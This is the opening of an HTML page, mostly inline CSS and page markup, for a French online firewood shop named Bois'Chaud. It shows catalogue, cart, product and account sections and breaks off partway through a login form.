<!DOCTYPE html>
<html lang="fr">
<head>
<meta charset="UTF-8" />
<meta name="viewport" content="width=device-width, initial-scale=1.0" />
<title>Bois'Chaud - Bois de chauffage 2026/2027</title>
<link rel="icon" href="data:image/svg+xml,<svg xmlns='http://www.w3.org/2000/svg' viewBox='0 0 100 100'><text y='.9em' font-size='90'>🪵</text></svg>" />
<link rel="stylesheet" href="https://cdnjs.cloudflare.com/ajax/libs/font-awesome/6.5.0/css/all.min.css" />
<link href="https://fonts.googleapis.com/css2?family=Playfair+Display:wght@400;600;700&family=Inter:wght@300;400;500;600;700&display=swap" rel="stylesheet" />
<link rel="stylesheet" href="https://unpkg.com/leaflet@1.9.4/dist/leaflet.css" />
<style>
*{margin:0;padding:0;box-sizing:border-box;}
:root{--couleur-primaire:#1a0f0a;--couleur-secondaire:#6b3f2a;--couleur-accent:#c87a2e;--couleur-dore:#d4a74a;--couleur-fond:#f7f2ec;--couleur-texte:#1e1814;--couleur-gris:#7a6e64;--couleur-vert:#2d7d46;--couleur-rouge:#e74c3c;--font-titre:'Playfair Display',serif;--font-texte:'Inter',sans-serif;--ombre:0 20px 60px rgba(26,15,10,0.08);--ombre-lourde:0 30px 80px rgba(26,15,10,0.15);--transition:0.35s cubic-bezier(0.25,0.46,0.45,0.94);--radius:16px;}
html{scroll-behavior:smooth;}
body{font-family:var(--font-texte);background:var(--couleur-fond);color:var(--couleur-texte);line-height:1.7;overflow-x:hidden;}
body.menu-ouvert{overflow:hidden;}
a{text-decoration:none;color:inherit;}
img{max-width:100%;display:block;}
button{-webkit-tap-highlight-color:transparent;touch-action:manipulation;}
.container{max-width:1280px;margin:0 auto;padding:0 30px;}
header{background:var(--couleur-primaire);padding:0 30px;position:sticky;top:0;z-index:1000;box-shadow:0 2px 25px rgba(0,0,0,0.4);}
.header-inner{display:flex;justify-content:space-between;align-items:center;max-width:1280px;margin:0 auto;height:76px;position:relative;}
.logo{font-family:var(--font-titre);font-size:1.8rem;color:#fff;letter-spacing:1px;display:flex;align-items:center;gap:10px;cursor:pointer;user-select:none;}
.logo i{color:var(--couleur-dore);font-size:1.6rem;}
.logo span{color:var(--couleur-dore);}
.logo small{font-size:0.6rem;font-family:var(--font-texte);font-weight:300;display:block;letter-spacing:3px;color:rgba(255,255,255,0.35);}
.nav-menu{display:flex;gap:4px;list-style:none;align-items:center;flex-wrap:wrap;}
.nav-menu li{list-style:none;}
.nav-menu button{background:none;border:none;color:rgba(255,255,255,0.7);padding:10px 18px;border-radius:50px;font-weight:500;font-size:0.9rem;transition:var(--transition);cursor:pointer;font-family:var(--font-texte);position:relative;}
.nav-menu button:hover{color:#fff;background:rgba(212,167,74,0.1);}
.nav-menu button.actif{color:#fff;}
.nav-menu button.actif::after{content:'';position:absolute;bottom:4px;left:50%;transform:translateX(-50%);width:20px;height:2px;background:var(--couleur-dore);border-radius:2px;}
.btn-panier-nav{background:var(--couleur-dore)!important;color:var(--couleur-primaire)!important;padding:8px 22px!important;font-weight:700!important;display:flex!important;align-items:center;gap:10px;}
.btn-panier-nav:hover{background:#e8c05a!important;transform:scale(1.04);}
.badge-nav{background:var(--couleur-primaire);color:var(--couleur-dore);border-radius:50%;width:26px;height:26px;display:flex;align-items:center;justify-content:center;font-size:0.75rem;font-weight:700;}
.burger{display:none;flex-direction:column;gap:5px;cursor:pointer;background:none;border:none;padding:8px;z-index:1100;}
.burger span{width:28px;height:2px;background:#fff;border-radius:5px;transition:var(--transition);display:block;}
.burger.active span:nth-child(1){transform:rotate(45deg) translate(5px,5px);}
.burger.active span:nth-child(2){opacity:0;}
.burger.active span:nth-child(3){transform:rotate(-45deg) translate(5px,-5px);}
.promo-bar{background:linear-gradient(135deg,#c87a2e,#d4a74a);color:#1a0f0a;text-align:center;padding:10px 20px;font-weight:600;font-size:0.9rem;position:relative;overflow:hidden;}
.promo-bar::before{content:'🔥 ';}
.promo-bar::after{content:'';position:absolute;top:0;left:-100%;width:100%;height:100%;background:linear-gradient(90deg,transparent,rgba(255,255,255,0.15),transparent);animation:shimmer 3s infinite;pointer-events:none;}
@keyframes shimmer{0%{left:-100%;}100%{left:100%;}}
.page{display:none;animation:fadePage 0.4s ease;}
.page.active{display:block;}
@keyframes fadePage{from{opacity:0;transform:translateY(20px);}to{opacity:1;transform:translateY(0);}}
.toast{position:fixed;top:100px;right:30px;background:var(--couleur-primaire);color:#fff;padding:16px 28px;border-radius:12px;box-shadow:var(--ombre-lourde);z-index:3000;transform:translateX(120%);transition:transform 0.4s cubic-bezier(0.25,0.46,0.45,0.94);font-weight:500;display:flex;align-items:center;gap:12px;border-left:4px solid var(--couleur-dore);max-width:400px;pointer-events:none;}
.toast.show{transform:translateX(0);}
.toast i{color:var(--couleur-dore);font-size:1.2rem;}
.panier-flottant{position:fixed;bottom:30px;right:30px;background:var(--couleur-primaire);color:#fff;border-radius:60px;padding:14px 26px;display:flex;align-items:center;gap:16px;box-shadow:0 10px 40px rgba(0,0,0,0.35);z-index:999;cursor:pointer;transition:var(--transition);border:none;font-family:var(--font-texte);font-size:0.95rem;font-weight:600;}
.panier-flottant:hover{transform:scale(1.05);}
.panier-flottant .badge{background:var(--couleur-dore);color:var(--couleur-primaire);border-radius:50%;width:30px;height:30px;display:flex;align-items:center;justify-content:center;font-weight:700;font-size:0.8rem;}
.panier-drop{position:fixed;bottom:100px;right:30px;width:400px;max-height:520px;overflow-y:auto;background:#fff;border-radius:var(--radius);box-shadow:var(--ombre-lourde);padding:28px;z-index:998;display:none;}
.panier-drop.ouvert{display:block;animation:fadePage 0.25s ease;}
.panier-drop h3{font-family:var(--font-titre);border-bottom:2px solid #eee;padding-bottom:14px;margin-bottom:14px;}
.panier-drop .item{display:flex;justify-content:space-between;padding:10px 0;border-bottom:1px solid #f0f0f0;font-size:0.95rem;gap:10px;}
.panier-drop .item .suppr{color:var(--couleur-rouge);cursor:pointer;font-weight:700;}
.panier-drop .total{font-size:1.3rem;font-weight:700;text-align:right;padding:15px 0 12px;border-top:2px solid var(--couleur-primaire);margin-top:8px;}
.btn-commander{width:100%;padding:14px;background:var(--couleur-vert);color:#fff;border:none;border-radius:50px;font-weight:700;font-size:1rem;cursor:pointer;}
.panier-drop .vide{color:var(--couleur-gris);text-align:center;padding:30px 0;}
.hero{background:linear-gradient(135deg,#1a0f0a 0%,#3d2417 100%);color:#fff;padding:90px 0 70px;position:relative;overflow:hidden;}
.hero::before{content:'';position:absolute;top:-40%;right:-10%;width:700px;height:700px;background:radial-gradient(circle,rgba(212,167,74,0.06) 0%,transparent 70%);border-radius:50%;}
.hero-grid{display:grid;grid-template-columns:1fr 1fr;gap:60px;align-items:center;position:relative;z-index:2;}
.hero h1{font-family:var(--font-titre);font-size:3.8rem;line-height:1.1;margin-bottom:18px;}
.hero h1 span{color:var(--couleur-dore);}
.hero p{font-size:1.15rem;color:rgba(255,255,255,0.65);max-width:500px;margin-bottom:35px;}
.btn-hero{display:inline-block;background:var(--couleur-dore);color:var(--couleur-primaire);padding:16px 50px;border-radius:50px;font-weight:700;font-size:1.05rem;border:none;cursor:pointer;font-family:var(--font-texte);}
.btn-hero:hover{transform:translateY(-3px);box-shadow:0 15px 40px rgba(212,167,74,0.25);}
.hero-stats{display:grid;grid-template-columns:repeat(3,1fr);gap:20px;margin-top:35px;}
.hero-stats div{text-align:center;padding:15px;background:rgba(255,255,255,0.04);border-radius:12px;}
.hero-stats .chiffre{font-family:var(--font-titre);font-size:2.2rem;color:var(--couleur-dore);display:block;}
.hero-stats .label{font-size:0.75rem;color:rgba(255,255,255,0.4);text-transform:uppercase;letter-spacing:1.5px;}
.hero-image img{border-radius:20px;max-height:450px;object-fit:cover;box-shadow:0 30px 80px rgba(0,0,0,0.35);width:100%;}
.section-boutique{padding:90px 0;background:var(--couleur-fond);}
.titre-section{text-align:center;font-family:var(--font-titre);font-size:3rem;margin-bottom:10px;}
.titre-section span{color:var(--couleur-secondaire);}
.sous-titre{text-align:center;color:var(--couleur-gris);font-size:1.1rem;margin-bottom:50px;}
.grille-produits{display:grid;grid-template-columns:repeat(auto-fit,minmax(270px,1fr));gap:35px;}
.carte-produit{background:#fff;border-radius:var(--radius);overflow:hidden;box-shadow:var(--ombre);transition:var(--transition);position:relative;cursor:pointer;}
.carte-produit:hover{transform:translateY(-10px);box-shadow:var(--ombre-lourde);}
.badge-promo{position:absolute;top:15px;left:15px;background:var(--couleur-rouge);color:#fff;padding:4px 16px;border-radius:50px;font-size:0.7rem;font-weight:700;z-index:5;}
.img-wrapper{height:230px;overflow:hidden;background:#e8e0d6;}
.img-wrapper img{width:100%;height:100%;object-fit:cover;transition:var(--transition);}
.carte-produit:hover .img-wrapper img{transform:scale(1.06);}
.infos{padding:24px;}
.infos h3{font-family:var(--font-titre);font-size:1.5rem;color:var(--couleur-primaire);}
.desc{color:var(--couleur-gris);font-size:0.9rem;margin:4px 0 12px;}
.prix-ligne{display:flex;align-items:baseline;gap:14px;flex-wrap:wrap;}
.prix-original{font-size:0.95rem;color:#bbb;text-decoration:line-through;}
.prix-final{font-size:1.8rem;font-weight:700;color:var(--couleur-accent);}
.badge-reduc{background:var(--couleur-rouge);color:#fff;padding:2px 14px;border-radius:50px;font-size:0.7rem;font-weight:700;}
.stock{color:var(--couleur-vert);font-size:0.8rem;font-weight:600;margin:10px 0 16px;display:flex;align-items:center;gap:6px;}
.btn-ajout{width:100%;padding:14px;background:var(--couleur-primaire);color:#fff;border:none;border-radius:50px;font-weight:600;font-size:0.95rem;cursor:pointer;font-family:var(--font-texte);}
.btn-ajout:hover{background:var(--couleur-secondaire);}
.filtres{display:flex;flex-wrap:wrap;gap:15px;margin-bottom:40px;background:#fff;padding:25px;border-radius:var(--radius);box-shadow:var(--ombre);}
.filtres select,.filtres input{padding:12px 18px;border:2px solid #e8e0d6;border-radius:10px;font-family:var(--font-texte);font-size:0.95rem;background:var(--couleur-fond);flex:1;min-width:160px;}
.filtres button{padding:12px 35px;background:var(--couleur-primaire);color:#fff;border:none;border-radius:50px;font-weight:600;cursor:pointer;font-family:var(--font-texte);}
.filtres .btn-reset{background:#eee;color:var(--couleur-texte);padding:12px 25px;}
#resultatsFiltres{margin-bottom:15px;color:var(--couleur-gris);font-size:0.95rem;}
.breadcrumb{font-size:0.9rem;color:var(--couleur-gris);margin-bottom:30px;}
.breadcrumb button{background:none;border:none;color:var(--couleur-accent);cursor:pointer;font-family:var(--font-texte);}
.produit-detail{display:grid;grid-template-columns:1fr 1fr;gap:60px;background:#fff;border-radius:var(--radius);padding:40px;box-shadow:var(--ombre-lourde);}
.produit-detail img{border-radius:var(--radius);width:100%;height:400px;object-fit:cover;}
#produitTitre{font-family:var(--font-titre);font-size:2.8rem;color:var(--couleur-primaire);}
.prix-ligne-produit{display:flex;align-items:baseline;gap:16px;margin:12px 0 8px;flex-wrap:wrap;}
#produitPrixOriginal{font-size:1.2rem;color:#bbb;text-decoration:line-through;}
#produitPrixFinal{font-size:2.8rem;font-weight:700;color:var(--couleur-accent);}
.badge-reduc-lg{background:var(--couleur-rouge);color:#fff;padding:4px 16px;border-radius:50px;font-size:0.8rem;font-weight:700;}
.stock-info{color:var(--couleur-vert);font-weight:600;margin:8px 0 16px;}
#produitDescription{color:var(--couleur-gris);margin:16px 0 20px;font-size:1.05rem;}
.quantite-ligne{display:flex;align-items:center;gap:15px;margin:20px 0;}
.quantite-ligne input{width:80px;padding:12px;border:2px solid #e0d6c8;border-radius:10px;text-align:center;font-size:1.1rem;font-weight:600;}
.btn-group-produit{display:flex;gap:12px;flex-wrap:wrap;margin-top:10px;}
.btn-ajout-produit,.btn-voir-panier{flex:1;min-width:200px;padding:18px 30px;border:none;border-radius:50px;font-weight:700;font-size:1.05rem;cursor:pointer;font-family:var(--font-texte);}
.btn-ajout-produit{background:var(--couleur-primaire);color:#fff;}
.btn-voir-panier{background:var(--couleur-vert);color:#fff;}
.btn-retour-boutique{width:100%;margin-top:12px;padding:14px;background:#fff;color:var(--couleur-primaire);border:2px solid var(--couleur-primaire);border-radius:50px;font-weight:600;font-size:0.95rem;cursor:pointer;font-family:var(--font-texte);}
.hero-compte,.hero-section,.hero-panier,.hero-paiement{background:linear-gradient(135deg,#1a0f0a,#3d2417);color:#fff;padding:50px 0;border-radius:var(--radius);text-align:center;margin-bottom:40px;}
.hero-compte h1,.hero-section h1,.hero-panier h1,.hero-paiement h1{font-family:var(--font-titre);font-size:3.5rem;}
.hero-compte span,.hero-section span,.hero-panier span,.hero-paiement span{color:var(--couleur-dore);}
.hero-section p,.hero-paiement p{color:rgba(255,255,255,0.6);font-size:1.1rem;margin-top:8px;}
.section-compte{padding:60px 0 90px;}
.info-note{background:#fef8ec;border:1px solid #f0d9a8;color:#8a6d1a;padding:14px 20px;border-radius:12px;margin:0 auto 25px;font-size:0.9rem;display:flex;align-items:center;gap:10px;max-width:900px;}
#compteConnecte{background:#fff;padding:40px;border-radius:var(--radius);box-shadow:var(--ombre);max-width:600px;margin:0 auto;text-align:center;}
#compteConnecte i.fa-user-circle{font-size:4rem;color:var(--couleur-dore);margin-bottom:15px;}
#compteConnecte h2{font-family:var(--font-titre);font-size:2rem;}
#compteConnecte h2 span{color:var(--couleur-secondaire);}
#compteConnecte p{color:var(--couleur-gris);margin:10px 0 20px;}
.compte-actions{display:flex;gap:15px;justify-content:center;flex-wrap:wrap;}
.btn-compte-success,.btn-compte-danger{padding:14px 35px;border:none;border-radius:50px;font-weight:700;cursor:pointer;font-family:var(--font-texte);color:#fff;}
.btn-compte-success{background:var(--couleur-vert);}
.btn-compte-danger{background:var(--couleur-rouge);}
.compte-grid{display:grid;grid-template-columns:1fr 1fr;gap:50px;}
.compte-card{background:#fff;padding:40px;border-radius:var(--radius);box-shadow:var(--ombre);}
.compte-card h2{font-family:var(--font-titre);font-size:2rem;margin-bottom:8px;}
.sous-titre-card{color:var(--couleur-gris);margin-bottom:25px;}
.compte-card input{width:100%;padding:14px 18px;border:2px solid #e8e0d6;border-radius:12px;font-size:1rem;font-family:var(--font-texte);margin-bottom:16px;background:var(--couleur-fond);}
.compte-card input:focus{outline:none;border-color:var(--couleur-accent);background:#fff;box-shadow:0 0 0 4px rgba(200,122,46,0.1);}
.btn-compte{width:100%;padding:16px;border:none;border-radius:50px;font-weight:700;font-size:1.05rem;cursor:pointer;font-family:var(--font-texte);color:#fff;}
.btn-compte.primary{background:var(--couleur-primaire);}
.btn-compte.success{background:var(--couleur-vert);}
.section-paiement{padding:60px 0 90px;}
.auth-alert{background:#e8f5ed;border:1px solid #a8d5b8;color:#1e6b3a;padding:12px 20px;border-radius:12px;margin-bottom:20px;display:none;align-items:center;gap:10px;font-size:0.95rem;max-width:800px;margin-left:auto;margin-right:auto;}
.auth-alert.show{display:flex;}
.paiement-grid{display:grid;grid-template-columns:1fr 1fr;gap:50px;}
.recap-commande,.form-paiement{background:#fff;padding:35px;border-radius:var(--radius);box-shadow:var(--ombre);}
.recap-commande{align-self:start;}
.recap-commande h2,.form-paiement h2{font-family:var(--font-titre);font-size:1.8rem;margin-bottom:20px;display:flex;align-items:center;gap:10px;}
.recap-commande h2 i,.form-paiement h2 i{color:var(--couleur-dore);}
.recap-commande .ligne{display:flex;justify-content:space-between;padding:10px 0;border-bottom:1px solid #f0ece6;}
.recap-commande .ligne.total{font-size:1.5rem;font-weight:700;border-bottom:none;padding-top:15px;color:var(--couleur-accent);}
.recap-commande .label{color:var(--couleur-gris);}
.recap-commande .value{font-weight:600;}
.form-paiement .sous-titre{color:var(--couleur-gris);margin-bottom:15px;}
.form-subtitle{font-family:var(--font-titre);font-size:1.1rem;margin:15px 0 12px;color:var(--couleur-secondaire);display:flex;align-items:center;gap:8px;}
.form-paiement input[type="text"],.form-paiement input[type="email"],.form-paiement input[type="tel"]{width:100%;padding:14px 18px;border:2px solid #e8e0d6;border-radius:12px;font-size:1rem;font-family:var(--font-texte);margin-bottom:12px;background:#faf8f5;}
.form-paiement input:focus{outline:none;border-color:var(--couleur-accent);background:#fff;box-shadow:0 0 0 4px rgba(200,122,46,0.1);}
.btn-payer{width:100%;padding:18px;background:var(--couleur-vert);color:#fff;border:none;border-radius:50px;font-weight:700;font-size:1.1rem;cursor:pointer;margin-top:15px;font-family:var(--font-texte);display:flex;align-items:center;justify-content:center;gap:12px;}
.paiement-securise{text-align:center;margin-top:18px;font-size:0.85rem;color:var(--couleur-gris);}
.mode-paiement{display:grid;grid-template-columns:1fr 1fr;gap:12px;margin-bottom:16px;}
.mode-option{display:flex;align-items:center;gap:10px;padding:14px 18px;border:2px solid #e8e0d6;border-radius:12px;cursor:pointer;background:#faf8f5;transition:all .25s ease;font-weight:500;}
.mode-option:hover{border-color:#c87a2e;background:#fff;}
.mode-option input[type="radio"]{accent-color:#c87a2e;}
.mode-option:has(input:checked){border-color:#c87a2e;background:#fef8ec;font-weight:700;}
.rib-card{background:linear-gradient(135deg,#1a0f0a,#3d2417);color:#fff;border-radius:12px;padding:22px;margin:10px 0 20px;}
.rib-card h4{font-family:var(--font-titre);font-size:1.1rem;color:var(--couleur-dore);margin-bottom:12px;}
.rib-titulaire{font-size:0.95rem;margin-bottom:12px;}
.rib-table{width:100%;border-collapse:collapse;margin-bottom:12px;font-size:0.9rem;}
.rib-table th{text-align:left;padding:6px 10px;color:var(--couleur-dore);font-weight:600;width:90px;}
.rib-table td{padding:6px 10px;color:#fff;font-family:'Courier New',monospace;letter-spacing:1px;}
.rib-info{font-size:0.8rem;color:rgba(255,255,255,0.65);padding-top:10px;border-top:1px solid rgba(255,255,255,0.1);display:flex;gap:8px;align-items:flex-start;}
.rib-info i{color:var(--couleur-dore);margin-top:3px;}
#binInfo{font-size:0.85rem;color:var(--couleur-gris);margin:-6px 0 12px 4px;min-height:20px;display:flex;align-items:center;gap:6px;}
#binInfo strong{color:var(--couleur-accent);}
#binInfo.loading{color:var(--couleur-gris);font-style:italic;}
#binInfo.error{color:var(--couleur-rouge);}
#binInfo.success{color:var(--couleur-vert);}
.section-confirmation{padding:80px 0 100px;text-align:center;}
.icon-success{font-size:6rem;color:var(--couleur-vert);margin-bottom:20px;}
.section-confirmation h1{font-family:var(--font-titre);font-size:3.5rem;color:var(--couleur-primaire);}
.section-confirmation h1 span{color:var(--couleur-vert);}
.section-confirmation .sous-titre{font-size:1.2rem;color:var(--couleur-gris);margin:10px 0 30px;}
.commande-info{background:#fff;padding:40px;border-radius:var(--radius);box-shadow:var(--ombre);max-width:600px;margin:0 auto 30px;text-align:left;}
.num-cmd{font-size:1.8rem;font-weight:700;color:var(--couleur-accent);text-align:center;margin-bottom:20px;}
.commande-info p{color:var(--couleur-gris);margin-top:8px;padding:8px 0;border-bottom:1px dashed #f0ece6;}
.commande-info strong{color:var(--couleur-texte);}
.btn-retour{display:inline-block;padding:16px 50px;background:var(--couleur-primaire);color:#fff;border-radius:50px;font-weight:700;border:none;cursor:pointer;font-family:var(--font-texte);font-size:1rem;}
.faq-grid{display:grid;grid-template-columns:1fr 1fr;gap:30px;}
.faq-item{background:#fff;padding:30px;border-radius:var(--radius);box-shadow:var(--ombre);cursor:pointer;transition:var(--transition);}
.faq-item:hover{transform:translateY(-5px);box-shadow:var(--ombre-lourde);}
.question{display:flex;justify-content:space-between;align-items:center;gap:15px;}
.question h3{font-family:var(--font-titre);font-size:1.2rem;color:var(--couleur-primaire);}
.question i{color:var(--couleur-dore);transition:var(--transition);}
.reponse{max-height:0;overflow:hidden;transition:max-height 0.4s ease;}
.reponse p{color:var(--couleur-gris);margin-top:15px;padding-top:15px;border-top:1px solid #eee;}
.faq-item.open .question i{transform:rotate(180deg);}
.faq-item.open .reponse{max-height:300px;}
.map-container{border-radius:var(--radius);overflow:hidden;box-shadow:var(--ombre-lourde);height:450px;position:relative;}
#map{height:100%;width:100%;}
.map-overlay{position:absolute;bottom:30px;left:30px;background:rgba(26,15,10,0.85);backdrop-filter:blur(10px);color:#fff;padding:18px 28px;border-radius:12px;z-index:10;max-width:300px;}
.map-overlay h4{font-family:var(--font-titre);font-size:1.1rem;margin-bottom:4px;}
.map-overlay p{font-size:0.85rem;color:rgba(255,255,255,0.6);}
.form-contact{background:#fff;padding:40px;border-radius:var(--radius);box-shadow:var(--ombre);max-width:600px;margin:0 auto;}
.form-contact input,.form-contact textarea{width:100%;padding:14px 18px;border:2px solid #e8e0d6;border-radius:12px;font-size:1rem;font-family:var(--font-texte);margin-bottom:16px;background:var(--couleur-fond);}
.form-contact textarea{height:140px;resize:vertical;}
.form-contact button{padding:16px 50px;background:var(--couleur-primaire);color:#fff;border:none;border-radius:50px;font-weight:700;font-size:1.05rem;cursor:pointer;font-family:var(--font-texte);width:100%;}
.empty-panier{background:#fff;padding:50px;border-radius:var(--radius);text-align:center;box-shadow:var(--ombre);}
.empty-panier i{font-size:3.5rem;opacity:0.2;display:block;margin-bottom:15px;}
.empty-panier p{font-size:1.1rem;color:var(--couleur-gris);}
.empty-panier button{margin-top:15px;padding:12px 35px;background:var(--couleur-dore);color:var(--couleur-primaire);border:none;border-radius:50px;font-weight:600;cursor:pointer;font-family:var(--font-texte);}
.panier-card{background:#fff;padding:35px;border-radius:var(--radius);box-shadow:var(--ombre);}
.panier-card h2{font-family:var(--font-titre);font-size:1.8rem;margin-bottom:25px;}
.panier-item{display:flex;align-items:center;gap:20px;padding:15px 0;border-bottom:1px solid #f0ece6;}
.panier-item img{width:80px;height:80px;object-fit:cover;border-radius:10px;}
.panier-item-info{flex:1;}
.panier-item-info strong{font-family:var(--font-titre);font-size:1.2rem;}
.panier-item-info p{color:var(--couleur-gris);font-size:0.9rem;}
.panier-item-total{text-align:right;}
.panier-item-total div{font-weight:700;color:var(--couleur-accent);font-size:1.2rem;}
.panier-item-total button{background:none;border:none;color:var(--couleur-rouge);cursor:pointer;font-size:0.85rem;}
.panier-total-ligne{display:flex;justify-content:space-between;margin-top:25px;padding-top:20px;border-top:2px solid var(--couleur-primaire);}
.panier-total-ligne span:first-child{font-size:1.3rem;font-weight:700;}
.panier-total-ligne span:last-child{font-size:1.5rem;font-weight:700;color:var(--couleur-accent);}
.btn-commander-panier{width:100%;margin-top:20px;padding:18px;background:var(--couleur-vert);color:#fff;border:none;border-radius:50px;font-weight:700;font-size:1.1rem;cursor:pointer;font-family:var(--font-texte);}
@media (max-width:1024px){.hero-grid{grid-template-columns:1fr;text-align:center;}.hero p{margin-left:auto;margin-right:auto;}.hero-stats{justify-content:center;}.paiement-grid{grid-template-columns:1fr;}.compte-grid{grid-template-columns:1fr;}.produit-detail{grid-template-columns:1fr;padding:30px;gap:30px;}}
@media (max-width:768px){.nav-menu{display:none;flex-direction:column;position:absolute;top:76px;left:-30px;right:-30px;background:var(--couleur-primaire);padding:25px 30px;gap:6px;border-top:1px solid rgba(255,255,255,0.04);box-shadow:0 20px 40px rgba(0,0,0,0.3);z-index:1050;}.nav-menu.ouvert{display:flex;}.nav-menu li{width:100%;}.nav-menu button{padding:12px 20px;width:100%;text-align:left;}.nav-menu .btn-panier-nav{width:auto;display:inline-flex;justify-content:flex-start;}.burger{display:flex;}.hero h1{font-size:2.4rem;}.panier-drop{width:calc(100% - 40px);right:20px;bottom:90px;}.grille-produits{grid-template-columns:1fr 1fr;gap:20px;}.faq-grid{grid-template-columns:1fr;}.toast{right:15px;left:15px;max-width:none;}.mode-paiement{grid-template-columns:1fr;}}
@media (max-width:500px){.grille-produits{grid-template-columns:1fr;}.hero h1{font-size:2rem;}.panier-flottant{padding:12px 18px;font-size:0.85rem;bottom:15px;right:15px;}.titre-section,.hero-section h1,.hero-compte h1,.hero-panier h1,.hero-paiement h1{font-size:2.2rem;}}
</style>
</head>
<body>

<header>
  <div class="header-inner">
    <div class="logo" onclick="naviguerVers('accueil')" role="button" tabindex="0">
      <i class="fas fa-tree"></i>
      <div>Bois'<span>Chaud</span><small>Depuis 1985</small></div>
    </div>
    <ul class="nav-menu" id="navMenu">
      <li><button type="button" class="actif" data-page="accueil">Accueil</button></li>
      <li><button type="button" data-page="boutique">Boutique</button></li>
      <li><button type="button" data-page="histoire">Histoire</button></li>
      <li><button type="button" data-page="livraison">Livraison</button></li>
      <li><button type="button" data-page="faq">Conseils</button></li>
      <li><button type="button" data-page="contact">Contact</button></li>
      <li><button type="button" data-page="compte" id="navCompte">Compte</button></li>
      <li><button type="button" data-page="panier" class="btn-panier-nav" id="btnPanierNav"><i class="fas fa-shopping-bag"></i><span class="badge-nav" id="panierCountNav">0</span></button></li>
    </ul>
    <button class="burger" id="burgerBtn" aria-label="Menu" aria-expanded="false" type="button"><span></span><span></span><span></span></button>
  </div>
</header>

<div class="promo-bar">-10% sur tout le catalogue · Livraison offerte dès 5 stères · 🪵 Réservez pour l'hiver 2025/2026</div>

<div class="toast" id="toast" role="status" aria-live="polite"><i class="fas fa-check-circle"></i><span id="toastMessage">Notification</span></div>

<button class="panier-flottant" id="btnPanier" type="button">
  <i class="fas fa-shopping-bag" style="font-size:1.2rem;"></i><span>Panier</span><span class="badge" id="panierCount">0</span>
</button>
<div class="panier-drop" id="panierDrop">
  <h3>🛒 Mon panier</h3>
  <div id="panierItems"><div class="vide">Votre panier est vide</div></div>
  <div class="total" id="panierTotal">Total : 0,00 €</div>
  <button class="btn-commander" onclick="passerAchat()" type="button">Commander maintenant</button>
</div>

<div class="page active" id="page-accueil">
  <section class="hero">
    <div class="container">
      <div class="hero-grid">
        <div>
          <h1>Le bois qui <span>chauffe</span> votre hiver</h1>
          <p>Préparez l'hiver 2025/2026 avec le meilleur bois de chauffage, sélectionné avec soin depuis 4 générations.</p>
          <button class="btn-hero" onclick="naviguerVers('boutique')" type="button"><i class="fas fa-arrow-right"></i> Découvrir nos bois</button>
          <div class="hero-stats">
            <div><span class="chiffre">40</span><span class="label">Années</span></div>
            <div><span class="chiffre">12</span><span class="label">Essences</span></div>
            <div><span class="chiffre">98%</span><span class="label">Satisfaits</span></div>
          </div>
        </div>
        <div class="hero-image"><img src="https://images.pexels.com/photos/30394260/pexels-photo-30394260.jpeg?w=800&h=500&fit=crop" alt="Bois" loading="lazy" /></div>
      </div>
    </div>
  </section>
  <section class="section-boutique">
    <div class="container">
      <h2 class="titre-section">Nos <span>best-sellers</span></h2>
      <p class="sous-titre">Les bois les plus populaires pour votre hiver</p>
      <div class="grille-produits" id="accueil-produits"></div>
    </div>
  </section>
</div>

<div class="page" id="page-boutique">
  <section class="section-boutique" style="padding-top:60px;">
    <div class="container">
      <h2 class="titre-section">Notre <span>catalogue</span></h2>
      <p class="sous-titre">Découvrez toutes nos essences de bois.</p>
      <div class="filtres">
        <select id="filtreEssence">
          <option value="all">Toutes les essences</option>
          <option value="Chêne">Chêne</option><option value="Hêtre">Hêtre</option>
          <option value="Sapin">Sapin</option><option value="Bouleau">Bouleau</option>
          <option value="Frêne">Frêne</option><option value="Châtaignier">Châtaignier</option>
          <option value="Pin">Pin</option><option value="Peuplier">Peuplier</option>
        </select>
        <input type="text" id="filtreRecherche" placeholder="🔍 Rechercher..." />
        <button type="button" onclick="appliquerFiltres()"><i class="fas fa-filter"></i> Filtrer</button>
        <button type="button" onclick="reinitialiserFiltres()" class="btn-reset"><i class="fas fa-undo"></i></button>
      </div>
      <div id="resultatsFiltres"><span id="nbResultats">8</span> produits disponibles</div>
      <div class="grille-produits" id="catalogue-complet"></div>
    </div>
  </section>
</div>

<div class="page" id="page-produit">
  <section style="padding:60px 0 90px;">
    <div class="container">
      <div class="breadcrumb">
        <button type="button" onclick="naviguerVers('accueil')">Accueil</button> &gt;
        <button type="button" onclick="naviguerVers('boutique')">Boutique</button> &gt;
        <span id="produitNomPage">Chêne</span>
      </div>
      <div class="produit-detail">
        <div><img id="produitImagePrincipale" src="" alt="Chêne" /></div>
        <div>
          <h1 id="produitTitre">Chêne</h1>
          <div class="prix-ligne-produit">
            <span id="produitPrixOriginal">89,00 €</span>
            <span id="produitPrixFinal">80,10 €</span>
            <span class="badge-reduc-lg">-10%</span>
          </div>
          <div class="stock-info"><i class="fas fa-check-circle"></i> <span id="produitStock">En stock</span></div>
          <p id="produitDescription"></p>
          <div class="quantite-ligne"><label>Quantité :</label><input type="number" id="quantiteProduit" value="1" min="1" max="20" /></div>
          <div class="btn-group-produit">
            <button type="button" onclick="ajouterPanierDepuisProduit()" class="btn-ajout-produit"><i class="fas fa-shopping-cart"></i> Ajouter au panier</button>
            <button type="button" onclick="ouvrirPanierFlottant()" class="btn-voir-panier"><i class="fas fa-receipt"></i> Voir mon panier</button>
          </div>
          <button type="button" onclick="naviguerVers('boutique')" class="btn-retour-boutique"><i class="fas fa-arrow-left"></i> Retour aux bois</button>
        </div>
      </div>
    </div>
  </section>
</div>

<div class="page" id="page-compte">
  <section class="section-compte">
    <div class="container">
      <div class="hero-compte"><h1>👤 <span>Mon compte</span></h1></div>
      <div class="info-note"><i class="fas fa-info-circle"></i><span><strong>Bon à savoir :</strong> Vous pouvez passer commande <strong>sans créer de compte</strong>.</span></div>
      <div id="compteConnecte" style="display:none;">
        <i class="fas fa-user-circle"></i>
        <h2>Bienvenue, <span id="nomUtilisateur"></span> !</h2>
        <p>Vous êtes connecté.</p>
        <div class="compte-actions">
          <button type="button" onclick="naviguerVers('boutique')" class="btn-compte-success"><i class="fas fa-shopping-bag"></i> Boutique</button>
          <button type="button" onclick="deconnexion()" class="btn-compte-danger"><i class="fas fa-sign-out-alt"></i> Déconnexion</button>
        </div>
      </div>
      <div class="compte-grid" id="compteFormulaires">
        <div class="compte-card">
          <h2>Connexion</h2>
          <p class="sous-titre-card">Connectez-vous <em>(optionnel)</em></p>
          <form onsubmit="connexion(event)" novalidate>
            <input type="email" id="loginEmail" placeholder="Email" required />
            <input type="password" id="loginPassword" placeholder="Mot de passe" required />
